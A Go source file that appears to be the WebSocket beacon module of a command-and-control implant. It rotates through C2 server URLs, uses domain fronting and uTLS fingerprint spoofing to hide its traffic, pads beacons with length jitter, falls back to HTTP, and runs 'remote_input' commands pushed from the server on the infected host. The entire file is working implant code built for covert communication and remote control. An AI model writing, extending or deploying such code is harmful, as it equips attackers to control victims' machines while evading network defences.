//go:build linux || windows || darwin
// +build linux windows darwin

package main

import (
	"bytes"
	"compress/gzip"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"strings"
	"sync"
	"time"

	"github.com/gorilla/websocket"
)

var (
	wssMu      sync.Mutex
	wssConn    *websocket.Conn
	wssConnURL string
	// wssRoundTripMu serializes full round-trips (dial + write + read) so
	// concurrent callers cannot interleave frames on the shared connection.
	wssRoundTripMu sync.Mutex
)

// The server may gzip a frame and wrap several messages in {"messages":[...]}.
// Allow bounded envelope overhead on the compressed wire frame; the decoded
// beacon payload itself remains capped at maxBeaconResponseBytes.
const maxWSBeaconFrameBytes = maxBeaconResponseBytes + 64*1024

type wsBatchEnvelope struct {
	Messages []json.RawMessage `json:"messages"`
}

func sendWSSBeacon(body []byte) []byte {
	startIdx := int(currentC2Idx.Load())
	urls := c2URLsSnapshot()
	// Length jitter is a websocket-frame concern: sendToC2 applies it again
	// on the HTTP fallback. Keep the unpadded envelope for that path, or the
	// server strips only the outer prefix and rejects the inner one as JSON.
	rawBody := body
	body = padBeaconBody(body)
	for i := 0; i < len(urls); i++ {
		idx := (startIdx + i) % len(urls)
		c2URL := urls[idx]
		beaconURI := beaconWSURI()
		wsURL, err := buildWSURL(c2URL, beaconURI)
		if err != nil {
			if Debug {
				fmt.Printf("[!] WS URL build failed for %s: %v\n", c2URL, err)
			}
			continue
		}
		resp, err := wssRoundTrip(wsURL, body)
		if err != nil {
			if Debug {
				fmt.Printf("[!] WS beacon to %s failed: %v\n", wsURL, err)
			}
			continue
		}
		currentC2Idx.Store(int32(idx))
		if Debug {
			fmt.Printf("[+] WS Beacon OK from %s, response %d bytes\n", wsURL, len(resp))
		}
		return resp
	}

	// Downgrade guard: an implant configured exclusively with encrypted C2
	// URLs must not silently continue over cleartext HTTP when every WSS
	// endpoint fails — that is exactly the network position an attacker wants.
	if c2URLListSecureOnly() {
		fmt.Println("[c2] WARN: all WebSocket endpoints failed and every configured C2 URL is encrypted; refusing cleartext HTTP fallback")
		return nil
	}
	fmt.Printf("[c2] WARN: all WebSocket endpoints failed, falling back to HTTP beacon (%d URL(s))\n", len(urls))
	return sendBeacon(rawBody)
}

func wssRoundTrip(wsURL string, body []byte) ([]byte, error) {
	wssRoundTripMu.Lock()
	defer wssRoundTripMu.Unlock()
	conn, err := wssDial(wsURL)
	if err != nil {
		return nil, err
	}
	_ = conn.SetWriteDeadline(time.Now().Add(15 * time.Second))
	// Binary frames: body-length jitter can append non-UTF-8 bytes.
	if err := conn.WriteMessage(websocket.BinaryMessage, body); err != nil {
		wssInvalidate()
		return nil, err
	}
	_ = conn.SetReadDeadline(time.Now().Add(30 * time.Second))
	conn.SetReadLimit(maxWSBeaconFrameBytes)
	for {
		_, frame, err := conn.ReadMessage()
		if err != nil {
			wssInvalidate()
			return nil, err
		}
		messages, err := decodeWSSBeaconFrame(frame, maxBeaconResponseBytes)
		if err != nil {
			wssInvalidate()
			return nil, err
		}
		var response []byte
		for _, message := range messages {
			handleWSSControl(message)
			if response == nil && isWSSBeaconResponse(message) {
				response = message
			}
		}
		if response != nil {
			return response, nil
		}
	}
}

// decodeWSSBeaconFrame accepts the three server wire shapes: a plain JSON
// envelope, a gzip-compressed envelope/batch, and an uncompressed batch. The
// output limit is applied after inflation so a gzip bomb cannot allocate an
// arbitrary buffer.
func decodeWSSBeaconFrame(frame []byte, limit int) ([][]byte, error) {
	if limit <= 0 || len(frame) == 0 || len(frame) > limit+64*1024 {
		return nil, fmt.Errorf("invalid WebSocket beacon frame size %d", len(frame))
	}
	data := frame
	if len(data) >= 2 && data[0] == 0x1f && data[1] == 0x8b {
		zr, err := gzip.NewReader(bytes.NewReader(data))
		if err != nil {
			return nil, fmt.Errorf("WebSocket gzip header: %w", err)
		}
		out, readErr := io.ReadAll(io.LimitReader(zr, int64(limit)+1))
		closeErr := zr.Close()
		if readErr != nil {
			return nil, fmt.Errorf("WebSocket gzip body: %w", readErr)
		}
		if closeErr != nil {
			return nil, fmt.Errorf("WebSocket gzip close: %w", closeErr)
		}
		if len(out) > limit {
			return nil, fmt.Errorf("WebSocket beacon frame expands beyond %d bytes", limit)
		}
		data = out
	}
	if !isWSSJSONObject(data) {
		return nil, fmt.Errorf("WebSocket beacon frame is not a JSON object")
	}
	var probe struct {
		Messages json.RawMessage `json:"messages"`
	}
	if err := json.Unmarshal(data, &probe); err != nil {
		return nil, err
	}
	if len(probe.Messages) == 0 {
		if len(data) > limit {
			return nil, fmt.Errorf("WebSocket beacon frame exceeds %d bytes", limit)
		}
		return [][]byte{data}, nil
	}
	if string(probe.Messages) == "null" {
		return nil, fmt.Errorf("WebSocket beacon batch is null")
	}
	var batch wsBatchEnvelope
	if err := json.Unmarshal(data, &batch); err != nil {
		return nil, fmt.Errorf("WebSocket beacon batch: %w", err)
	}
	if len(batch.Messages) == 0 {
		return nil, fmt.Errorf("WebSocket beacon batch is empty")
	}
	messages := make([][]byte, len(batch.Messages))
	for i, raw := range batch.Messages {
		if !isWSSJSONObject(raw) {
			return nil, fmt.Errorf("WebSocket batch message %d is invalid", i)
		}
		messages[i] = raw
	}
	return messages, nil
}

func isWSSJSONObject(raw []byte) bool {
	trimmed := bytes.TrimSpace(raw)
	return len(trimmed) >= 2 && trimmed[0] == '{' && json.Valid(trimmed)
}

func isWSSBeaconResponse(raw []byte) bool {
	var env struct {
		CipherB64 string `json:"c"`
		Seq       uint64 `json:"seq"`
		ECDHPub   string `json:"ecdh_pub"`
		MAC       string `json:"mac"`
		LastSeq   uint64 `json:"last_seq"`
	}
	if json.Unmarshal(raw, &env) != nil {
		return false
	}
	return env.CipherB64 != "" || env.ECDHPub != "" || env.MAC != "" || env.LastSeq > 0
}

// handleWSSControl consumes out-of-band controls that share the beacon socket.
// They are never returned to the beacon parser as if they were an envelope.
func handleWSSControl(raw []byte) {
	var control struct {
		Type      string          `json:"type"`
		InputType string          `json:"input_type"`
		Data      json.RawMessage `json:"data"`
	}
	if json.Unmarshal(raw, &control) != nil || control.Type != "remote_input" {
		return
	}
	if control.InputType == "" || len(control.Data) == 0 || len(control.Data) > 64*1024 {
		if Debug {
			fmt.Println("[!] WS remote_input control is malformed")
		}
		return
	}
	var event map[string]json.RawMessage
	if err := json.Unmarshal(control.Data, &event); err != nil || event == nil {
		if Debug {
			fmt.Println("[!] WS remote_input data is malformed")
		}
		return
	}
	eventType, _ := json.Marshal(control.InputType)
	event["type"] = eventType
	payload, err := json.Marshal(event)
	if err != nil {
		return
	}
	if _, err := remoteInputDispatch(string(payload)); err != nil && Debug {
		fmt.Printf("[!] WS remote_input failed: %v\n", err)
	}
}

func wssDial(wsURL string) (*websocket.Conn, error) {
	wssMu.Lock()
	defer wssMu.Unlock()
	if wssConn != nil && wssConnURL == wsURL {
		if err := wssConn.WriteControl(websocket.PingMessage, nil, time.Now().Add(3*time.Second)); err == nil {
			return wssConn, nil
		}
		_ = wssConn.Close()
		wssConn = nil
	} else if wssConn != nil {
		// C2 rotation: the cached connection points at a different endpoint.
		// Close it BEFORE overwriting, otherwise the old socket (and gorilla's
		// internal goroutines) leak one connection per rotation.
		_ = wssConn.Close()
		wssConn = nil
	}

	header := http.Header{}
	if DomainFront != "" {
		header.Set("Host", DomainFront)
	}
	header.Set("User-Agent", getActiveUserAgentFromConfig())
	for k, v := range getActiveHeaders() {
		if strings.EqualFold(k, "User-Agent") {
			continue
		}
		header.Set(k, v)
	}
	dialer := &websocket.Dialer{
		HandshakeTimeout:  10 * time.Second,
		NetDialContext:    (&net.Dialer{Timeout: 15 * time.Second}).DialContext,
		NetDialTLSContext: utlsDialContext,
	}
	conn, resp, err := dialer.Dial(wsURL, header)
	if err != nil {
		// An upgrade rejection still carries the server clock; learn it so the
		// retry (and any other transport) can correct a skewed host clock.
		if resp != nil {
			noteServerClock(resp.Header)
		}
		return nil, err
	}
	if resp != nil {
		noteServerClock(resp.Header)
	}
	conn.SetPongHandler(func(string) error {
		_ = conn.SetReadDeadline(time.Now().Add(90 * time.Second))
		return nil
	})
	wssConn = conn
	wssConnURL = wsURL
	return conn, nil
}

func wssInvalidate() {
	wssMu.Lock()
	defer wssMu.Unlock()
	if wssConn != nil {
		_ = wssConn.Close()
		wssConn = nil
	}
}

func buildWSURL(c2URL, path string) (string, error) {
	u, err := url.Parse(c2URL)
	if err != nil {
		return "", err
	}
	scheme := "ws"
	if u.Scheme == "https" || u.Scheme == "wss" {
		scheme = "wss"
	}
	host := u.Host
	if host == "" {
		host = u.Path
	}
	return fmt.Sprintf("%s://%s%s", scheme, host, path), nil
}
